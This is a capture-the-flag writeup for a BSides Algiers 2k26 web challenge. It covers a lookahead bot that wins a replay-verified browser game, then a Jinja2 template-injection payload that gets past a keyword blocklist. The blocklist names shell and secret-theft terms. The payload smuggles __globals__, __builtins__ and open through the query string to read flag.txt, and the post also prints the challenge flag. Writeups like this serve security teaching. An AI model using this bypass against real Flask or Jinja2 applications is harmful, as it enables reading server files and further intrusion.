---
title: "SSTI and slipping past a blocklist | BSides Algiers 2k26 Messmer writeup"
summary: "A Jinja2 template injection challenge with a blocklist. A record of winning a replay-verified bullet-hell game with a lookahead program to open the way, then moving blocked words into the query string to read flag.txt."
comment: "It starts with beating a bullet-hell game by looking ahead. That's one elaborate front door. Hiding the banned words in the query string is a trick worth remembering."
---

A writeup of "Elden Lord: Messmer the Impaler", a web challenge from BSides Algiers 2k26 CTF. The main theme is Jinja2 template injection that slips past a blocklist. Before you can reach it, you have to win a game that the server replays to verify.

> Don the armor that does not burn, and stand before Messmer in the Shadow Keep.
> His flame reads aloud what is written before it, yet recoils from every blasphemy.
> Speak a decree pure enough to pass the wards, and sharp enough to bite.

- Target: `https://web-elden-lord.challenges.bsides.shellmates.club` (the site shared by the Elden Lord series)
- Files: `dist.zip` (`app.py`, `start.sh`, `Dockerfile`, `docker-compose.yml`, `requirements.txt`, `README.md`). A single small Flask + Jinja2 app
- Tags: web, ssti, jinja2, filter-bypass, game-replay
- Flag: `shellmates{m3ssm3r_th3_1mp4l3rs_fl4m3}`

## First look

The provided `app.py` (key parts only):

```python
env = Environment()

WARDS = [
    "{{", "}}",
    "_", ".", "[", "]", "'", '"', "\\", "~",
    "class", "base", "mro", "subclass", "global", "builtin", "import",
    "os", "popen", "system", "subprocess", "eval", "exec", "open", "read",
    "flag", "config", "self", "lipsum", "cycler", "url", "flashed",
    "getattr", "char", "chr",
]

def warded(s: str):
    low = s.lower()
    return next((w for w in WARDS if w in low), None)

@app.post("/decree")
def decree():
    d = request.values.get("decree", "")
    bad = warded(d)                                       # (1) only checks the decree value
    if bad is not None:
        return {..., "warded": True, ...}, 400
    if len(d) > 8000:
        return {...}, 400
    try:
        out = env.from_string(d).render(request=request)  # (2) evaluates the input as a template
        return {"speaker": "Messmer, the Impaler", "flame": out}
```

`start.sh` also shows where the flag lives:

```sh
printf '%s\n' "$MESSMER_FLAG" > /srv/flag.txt
exec gunicorn -b 0.0.0.0:7000 -w 2 --timeout 30 --access-logfile - app:app
```

But the live site has no `/decree` (404 with `Cannot POST /decree`). The response headers are `Server: EldenPortalProxy` and `X-Powered-By: Express`, and the entry point is a login screen. The provided Flask app sits deep inside a larger site, and you cannot touch it until you get that far.

## The bugs

1. **SSTI (server-side template injection).** User text is evaluated directly as a Jinja2 template with `env.from_string(d).render(...)`. Write an expression and the server computes it.
2. **The blocklist only checks the `decree` value.** Other values in the query string (after `?` in the URL) pass straight through. And since `request` is passed to the template, an expression can pull those values out through `request.args`. Every string that contains a blocked word can be moved into the query string.
3. The blocklist also has gaps: `{{ }}` is blocked but `{% %}` works. `.` and `[ ]` are blocked but `|attr(...)` works. Quotes are blocked, but there are other ways to build strings.

## Attack

### 1. Get to the Land of Shadow

The order is: register → log in → finish the prologue → mark the "crossing" video into the Land of Shadow as watched. Which API to call is written in the JavaScript each page loads (for example `fetch(BASE + '/api/crossing/seen', ...)` in `crossing.js`).

```
POST /register                        (form: username, email, password)
POST /login                           (form: email, password)
POST /api/prologue/complete           (JSON: {})
POST /lands-between/api/crossing/seen (JSON: {})
GET  /lands-between/                  → map of the Land of Shadow
```

POSTs that send JSON must include `Content-Type: application/json`.

The map has "The Furnace" and "Shadow Keep". Opening `/lands-between/shadow-keep` shows the gate is shut:

> The gate of the Shadow Keep is shut, and behind it Messmer keeps his crusade. Iron will not hold against his flame. To the Furnace first: the armor waits there, and it does not burn.

The "armor that does not burn" in the challenge text was an item you get at the Furnace.

### 2. Read how the Furnace game works

`/lands-between/furnace` is a boss fight played in the browser (a game where you dodge bullets while shooting). Winning gives you the armor. The network code was in `furnace-client.js`:

```js
const r = await api('begin', { phase: 1 });          // POST /lands-between/api/furnace/begin
runId = r.body.runId;
sim = F.createSim(1, r.body.seed);                   // start from the seed the server chose
...
const fin = api('finish', { runId, log: F.encodeInputs(inputs, n), hash: F.stateHash(sim) });
```

All the game logic is in `furnace-sim.js` (486 lines), which starts like this:

```js
// This file is the whole game *logic*. The browser runs it to play; the server runs the very
// same file to replay a submitted run and decide whether the armor is earned. The client sends
// only the buttons held on each tick; the outcome is recomputed server-side from a seed the
// server chose.
```

So you only send "the buttons held on each tick (1/60 second)", and the server replays it with the same program to decide who won. Lying that "I won" does not work.

On the other hand, the only randomness is a custom generator seeded from the seed (mulberry32). It uses neither `Math.random` nor the clock. **Once you know the seed, everything that will come at you is fully determined.** So instead of playing by hand, we can let a program that looks ahead solve it.

Numbers I picked up from reading:

| Item | Value |
|---|---|
| Player HP | 3 |
| Boss HP | 1400 + 1400 + 1250 (3 phases) |
| Arrows | 1 every 6 ticks, 4 damage each |
| Meter | 1 bar per 160 damage dealt; 5 bars for a super (260 damage; you are invincible for the 212 ticks until it lands, and the boss does not move) |
| Blue glowing bullets | Taking one with a dash is a "parry". Adds 1 bar to the meter |
| Time limit | 300 seconds (18000 ticks) |

### 3. Write a lookahead program to win

The idea is simple: "actually try many moves, and pick the one that does not get hit and deals the most damage".

- Every 4 ticks, list candidates for the first move (9 movement directions × dash or not).
- For each candidate, copy the entire game state, and after that move, run continuations of "move in some direction for 10, 24 or 64 ticks, then stop" up to 64 ticks ahead.
- Score each result, and use the best continuation's score as the candidate's score. The score is "damage dealt + meter × 0.35 − hits × 3000". Death is a large penalty.
- Arrows fire constantly. When the meter reaches 5 bars, press super.

```js
const score = (st) => st.status === 'dead' ? -1e9 + st.tick
  : (st.status === 'won' ? 1e6 : 0) + F.progress(st) * 4050 + st.meter * 0.35
    - st.hits * 3000 - Math.abs(st.p.x - 300) * 0.01;

for (const m of MOVES) for (const dash of (s.prevIn & 32) ? [0] : [0, 32]) {
  const a = 16 | m | dash | sup;                       // 16 = shoot
  const c1 = clone(s); run(c1, a, 1); run(c1, a & ~32 & ~128, STEP - 1);
  let b = -Infinity;
  if (c1.status !== 'play') b = score(c1);
  else for (const d of MOVES) for (const k of (d === 0 ? [H] : KS)) {
    const c2 = clone(c1); run(c2, 16 | d, k); run(c2, 16, H - k);
    const sc = score(c2); if (sc > b) b = sc;
  }
  if (dash) b -= 1;                                    // slightly discourage wasted dashes
  if (b > best) { best = b; bestA = a; }
}
```

Dash and super only trigger on "the moment of pressing" (`pressed = input & ~s.prevIn`), so they are set for one tick and released on the next.

The copy includes the random generator's state, so the lookahead is not a "guess"; it is the same future as the real run. I did not teach it to parry, but since the meter raises the score, it went for parries on its own.

I did not run the `furnace-sim.js` downloaded from the site directly on my machine. I ran it inside a container with networking disabled:

```
docker run --rm --network none --memory 1g --cpus 2 -v .../sim:/sim:ro \
    node:22-alpine node /sim/bot.mjs <seed>
```

I first tried an arbitrary seed (12345), and in about 27 seconds it produced a flawless win (5560 ticks).

### 4. Win with the real seed and get the armor

The `begin` response (saved):

```
{"runId":"d2a9d019d38775d08c9b538c68da87f5","seed":2433358091,"phase":1,"tickHz":60}
```

The result of running with this seed (the record itself is long, so it is omitted):

```
{'status': 'won', 'cause': None, 'ticks': 5300, 'hp': 3, 'hits': 0, 'parries': 7, 'supers': 4,
 'n': 5300, 'hash': 'ad15efb6',
 'check': {'phase': 1, 'status': 'won', 'ticks': 5300, 'cause': None, 'hp': 3, 'hash': 'ad15efb6'}}
```

5300 ticks (about 88 seconds), 0 hits, 7 parries, 4 supers. `check` is the record replayed from the start with `replay`, and it matches the result.

Sending it to `finish` as `{runId, log, hash}` returned a response saying the armor was obtained (`armor` is `true`). I did not save the body of this response.

I thought "producing a fight that should take 88 seconds in a few seconds might look suspicious", so I waited for the in-game elapsed time after `begin` before sending. I did not check whether such a check actually exists.

### 5. Confirm the read-aloud at the Shadow Keep

Reopening `/lands-between/shadow-keep` with the armor showed an input field. The script in the page:

```js
// The flame console. The full rite needs words smuggled through the query string —
// set them in this page's URL (?x=...&cmd=...) and they ride along with thy decree.
var r=await fetch('/lands-between/api/messmer/decree'+location.search,
    {method:'POST',headers:{'Content-Type':'application/json'},
     body:JSON.stringify({decree:document.getElementById('decree').value})});
```

The live entry point is `POST /lands-between/api/messmer/decree` (with `decree` in JSON), and **the query string reaches the Flask app in the back as is**. Bug 2 from "The bugs" applies directly.

First I confirmed with a harmless expression that it gets evaluated. `{{ }}` is blocked, so I used `{% print(...) %}`.

```
decree = {% print(7*7) %} Arise
```

```
{"flame":"49 Arise","speaker":"Messmer, the Impaler"}
```

### 6. Read `flag.txt` without blocked words

In plain Python, what we want is this:

```python
request.application.__globals__["__builtins__"]["open"]("/srv/flag.txt").read()
```

`request.application` is a function, so it has `__globals__` (the variables of the module it lives in), and from there you can go to `__builtins__` (the built-in functions) → `open`. But `.`, `_`, `[`, quotes, `open`, `read`, `flag`, `global` and `builtin` are all blocked. I avoided them with these substitutions:

| What we want | Why it is blocked | Substitute |
|---|---|---|
| `{{ expr }}` | `{{` | `{% print(expr) %}` |
| `x.name` | `.` | `x\|attr(name string)` |
| `x["key"]` | `[` | `x\|attr("__getitem__")("key")` |
| the string `"args"` | quotes | `dict(args=1)\|list\|first` (first key of the dict = `"args"`) |
| `"__globals__"` etc. | `_` and blocked words | put it in the query string and fetch it with `request.args.get(...)` |

The key is combining the last two. Without quotes, the only strings you can build are "identifiers that contain no blocked word". But once you can build `args`, `get` and one-letter names, everything else can be pulled in from the query string.

```jinja
{% set a = request|attr(dict(args=1)|list|first) %}
{% set g = a|attr(dict(get=1)|list|first) %}
```

Now `g` is `request.args.get`. From here, `g(dict(a=1)|list|first)` means `request.args.get("a")`. Abbreviating that as `K(a)`, the `decree` I sent looks like this (in reality it is one line, written out in full):

```jinja
{% set a = ... %}{% set g = ... %}{% print(request|attr(K(a))|attr(K(b))|attr(K(c))(K(d))|attr(K(c))(K(e))(K(f))|attr(K(h))()) %}
```

Query string:

```
?a=application&b=__globals__&c=__getitem__&d=__builtins__&e=open&f=/srv/flag.txt&h=read
```

The flag location `/srv/flag.txt` comes from the provided `start.sh` and `Dockerfile` (`WORKDIR /srv`).

Before sending, check it locally against the blocklist (by eye, you will miss a blocked word that happens to appear inside `request` or `first`):

```python
bad = [w for w in WARDS if w in decree.lower()]
assert not bad, bad
```

## Result

`resp_full.bin` (the full saved response):

```
{"flame":"shellmates{m3ssm3r_th3_1mp4l3rs_fl4m3}\n","speaker":"Messmer, the Impaler"}
```

The trailing `\n` is the newline added by `printf '%s\n'` in `start.sh`. The response was ASCII only, with no invisible characters mixed in (this event sometimes hides fake flags in pages, so I checked at the byte level).

No commands were run. Reading one file was enough.

## Pitfalls

- Hitting `/decree` as in the provided files gave 404. The provided app sits deep inside the series' site, so I had to start by finding the entry point again. All the clues were in the JavaScript each page loads.
- I did not expect the "armor" to be a win in a bullet-hell game. At first I suspected a special header or permission (an HTML comment even mentions a "portal-key header"), but in the end it was not needed for this account.
- The game is verified by replay, so faking the result does not work. Rather than spending time looking for a "cheat hole" here, it was faster to read all of `furnace-sim.js` and solve it head-on.
- I did not save the `finish` response. Anything you will paste into a writeup later, save to a file on the spot.

## Takeaways

- With a blocklist, first look at **which input it checks**. If the template can read an input that is not checked (here, the query string), no blocklist is long enough.
- Jinja2 rewrites: `{{ }}` → `{% print() %}`, `.` and `[]` → `|attr()`, strings without quotes → `dict(name=1)|list|first`.
- In "a game the server replays to verify", if the seed and logic are public, the whole future is visible. A naive search that just copies the state and tries ahead was enough to win without taking a hit.
- When running a program downloaded from outside, do it inside a container with networking disabled.
